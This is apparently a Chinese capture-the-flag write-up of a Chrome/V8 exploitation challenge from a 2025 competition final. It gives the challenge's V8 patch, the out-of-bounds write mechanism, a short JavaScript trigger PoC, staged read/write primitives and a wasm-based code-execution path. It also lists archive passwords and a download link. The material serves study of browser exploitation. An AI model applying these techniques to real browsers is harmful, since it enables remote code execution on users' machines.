---
赛事: 强网杯（第九届）
年份: 2025
阶段: 决赛
题目: monotint
方向: Pwn
来源: https://bbs.kanxue.com/thread-289369.htm, https://github.com/CTF-Archives/2025-qwbs9-final, https://nese.team/awards/2025
抓取时间: 2026-12-13
完整度: 完整
---

# monotint / RW · Pwn（Chrome / V8 n-day 复现）

> **注意**：线下赛官方未公开正式题面文本。以下为据公开题解（看雪 flyyyy）与主办方说明还原的信息。

## 题目形态

- 下发一台**虚拟机**，内含 chrome 启动脚本 + 一段 V8 源码 diff。
- 启动命令：`/opt/chromium.org/chromium/chromium-browser --no-sandbox`
- Chrome 版本 **139.0.7258.128**，V8 **13.9.205.19**，commit 日期 8 月 4 日。
- 题目**未编译 V8 sandbox**（`v8_enable_sandbox = false`），因此只需 render 进程 RCE。
- 目标：弹计算器（证明任意代码执行）。主办方说明：展示机 CPU 为 Intel 14 代，**允许选手自行选择可证明完成任意代码执行的演示方式**。

## diff（两处，来自出题人 patch）

### ① `v8/src/builtins/builtins-object-gen.cc` —— `TF_BUILTIN(ObjectAssign, ObjectBuiltinsAssembler)`

删掉了对 `to` 对象 `properties` 字段的类型检查（原本 `LoadJSReceiverPropertiesOrHash(to)` 后 `GotoIf(TaggedIsSmi(properties), &slow_path)`，并有 CSA_DCHECK 要求是 EmptyFixedArray / PropertyArray）。删除后，`properties` 可以是 smi 或任意对象，快路径会把数据写进不该写的地方。

### ② `v8/src/objects/js-weak-refs.cc` —— `JSFinalizationRegistry::RemoveCellFromUnregisterTokenMap`

```diff
-  CHECK(entry.is_found());
+  DCHECK(entry.is_found());
```

把 `CHECK` 降级为 `DCHECK`，使「找不到 entry」的情况在 release 版不再 abort，而继续用 `entry = -1` 走下去。

> **附件**：线下赛官方未在 GitHub 公开附件。全部赛题附件由 @雾島风起時 提供，共享于百度网盘 `https://pan.baidu.com/s/53vxptLorTbbBJHrAPchfLw`。RW 题目压缩包密码 `qwb2025_433db40863f4297994e976ae96c78344`，AWDU-fox 压缩包密码 `qwb2025_0beada07e3af90ad163525043a08a425`。

## 分析

### 1. 漏洞机理：`ClearEntry(-1)` 越界写

`JSFinalizationRegistry::RegisterWeakCellWithUnregisterToken` 里：

```c
Tagged<Object> key = Object::GetOrCreateHash(isolate, weak_cell->unregister_token());
InternalIndex entry = key_map->FindEntry(isolate, key);
if (entry.is_found()) {
    Tagged<WeakCell> existing = key_map->ValueAt(entry);
    existing->set_key_list_prev(*weak_cell);
    weak_cell->set_key_list_next(existing);
}
```

`WeakCell` 的 `key_list_prev` 在 **+0x1c**、`key_list_next` 在 **+0x20**。

配合修改 ②：`registry.unregister(token)` 时 `entry` 变成 `-1`，`key_map->ClearEntry(-1)` → `Dictionary::ClearEntry` → `SetEntry(-1, the_hole, the_hole)`：

```
EntryToIndex(entry) = entry * kEntrySize + kElementsStartIndex
                    = -1 * 2 + 3 = 1
```

`SimpleNumberDictionaryShape`：`kHasDetails=false, kPrefixSize=0, kEntrySize=2`，`Derived::kEntryKeyIndex=0 / kEntryValueIndex=1` → 把 key_map 的 index 1、2 写成 the_hole（**0x7d9**）。

HashTable 头部布局（`HashTableBase`）：`slot[0]=kNumberOfElementsIndex, slot[1]=kNumberOfDeletedElementsIndex, slot[2]=kCapacityIndex, kPrefixStartIndex=3`。

修改前后内存实测（原文）：

```
改前: 0x...34: 0x00000002  (Elements)
      0x...38: 0x00000000  (DeletedElements)
      0x...3c: 0x00000008  (Capacity)
改后: Elements = 0x2, DeletedElements = 0x7d9, Capacity = 0x7d9
```

得到「DeletedElements / Capacity 都变成 0x7d9」的**越界 SimpleNumberDictionary**。

### 2. 触发 PoC

```js
registry.register(target, undefined, unregister_token);   // 让 token 拿到 hash
Object.assign(unregister_token, {});                      // 用修改①破坏 hash（两次）
Object.assign(unregister_token, {});
target = null;
gc({type: "major"});
registry.unregister(unregister_token);                    // 修改②让 entry=-1
```

`Object.assign` 快路径写入会破坏 `unregister_token` 的 hash 字段，之后再 unregister 就命中不了 entry。

### 3. 把不稳定越界变成固定偏移任意写（step1–step5）

- **step1**：布置 `victim_arr`（0x1000 个 `build_kv(0x11,0x11)`）、`arr_with_hash_object`（10000 个 `{}` 且 `weak_map.set(obj,0)` 强制生成 hash）；两次 `Object.assign`、`target=null`、major GC 触发越界。
- **step2** `corrupt_obj_get_hash()`：`for(current_hash = 1; current_hash < 0x100000; current_hash++)`（`HashField::kMax = 2^20-1`），每轮把 `victim_arr` 全填 `build_kv(current_hash, 0x11)`，遍历 `registry.unregister(arr_with_hash_object[i])`，用 `find_vic_idx` 找被破坏项（命中概率 10000/0x100000）；命中后复跑一次定位 `corrupt_obj_idx / corrupt_obj_hash`。
- **step3**：以 `build_kv(corrupt_obj_hash, i|1)` 逐地址试探（`i` 从 `0x1a0000` 到 `0x2000000`，步长 `0x100`），`registry.register(hash_obj, undefined, hash_obj)` 触发往 `i+0x1c` 写一个 WeakCell 指针；扫 `oob_arr` 找到被改写项，反推
  `oob_arr_element_addr = i + 0x1c - oob_arr_idx*8 - align_offset*4 - 8`；
  再 `target_addr = oob_arr_element_addr + 0x5 + 0x1`，用
  `build_kv(corrupt_obj_hash, target_addr - 0x1c)` 错位覆盖 array 的 length 字段 → `oob_arr.length = 0x10000000`，之后 `resize` 保持布局稳定（出题人技巧）。
- **step4**：放 `target_arr=[1.1..9.9]`、`ref_arr`、`ab=new ArrayBuffer(0x100)`、`dv=new DataView(ab)`、`obj_arr=[{},{}]`；扫 `oob_arr[i..i+4]` 匹配 `1.1/2.2/3.3/4.4/5.5` 得 `target_idx`；由 `elements_confused_idx = target_idx + 0x50/8`、`obj_arr_idx_offset = 0x21` 得到 `cage_read/cage_write` 的地址混淆槽。
- **step5**：Intel 14 代有 PKU 保护，直接跑 shellcode 会挂 → 用 **wasm 函数**（比 jit spray 稳定）内嵌汇编执行 `execve`，每次只改稳定的 `cmd_ptr`。弹计算器需要 X 权限：`export XAUTHORITY=/home/lll/.Xauthority; export DISPLAY=:100;`（自己机器用 vnc），下发虚拟机则动态查找授权文件。

## 环境搭建

```bash
git checkout 139.0.7258.128
gclient sync -D
cd v8 && patch -p1 < ./patch
gn gen out/x64.release
ninja -C out/x64.release -j 22 chrome
```

编译参数：

```
is_component_build=false  is_debug=false
symbol_level=2  blink_symbol_level=2  v8_symbol_level=2
dcheck_always_on=false  is_official_build=false
chrome_pgo_phase=0  v8_enable_sandbox=false
v8_enable_pointer_compression=true
```

d8 目标（`out/x64.release_v8`）：

```
target_cpu="x64"  v8_enable_backtrace=true
v8_enable_disassembler=true  v8_enable_object_print=true
v8_enable_verify_heap=true
```

调试加 `--js-flags="--allow-natives-syntax"`、`--auto-open-devtools-for-tabs`。

## 三个坑（原文总结）

1. 题目没编 V8 sandbox，本地编带 sandbox 的 chrome 纯属白费时间；
2. 弹计算器需要 `xauth` 给权限；
3. Intel 14 代的 PKU / 内存保护会让 shellcode 执行失败，绕过方式：jit spray 或 wasm 函数。

## 脚本

- `poc.js`：UAF 触发 + 越界字典验证（step1/step2 精简版）
- `exp.html`：完整 exploit（含 `lh_u32_to_f64` / `build_kv` / `corrupt_obj_get_hash` / `construct_oob_arr` / `cage_read` / `cage_write` 全套原语）

## flag

> 线下赛题，目标是弹计算器，无 CTF flag。公开题解未给出「通过」的具体截图之外的产物。

## 备注

- 出处：https://bbs.kanxue.com/thread-289369.htm （看雪 flyyyy《[原创] 强网杯S9 Real World - monotint》，2025-12-09）。
- 作者与 0x300R 组队参赛；最后一天 demo 的 4 题都因环境问题没有成功，包括这题的 monotint。
- 本题线下赛未进入分值榜前 5。
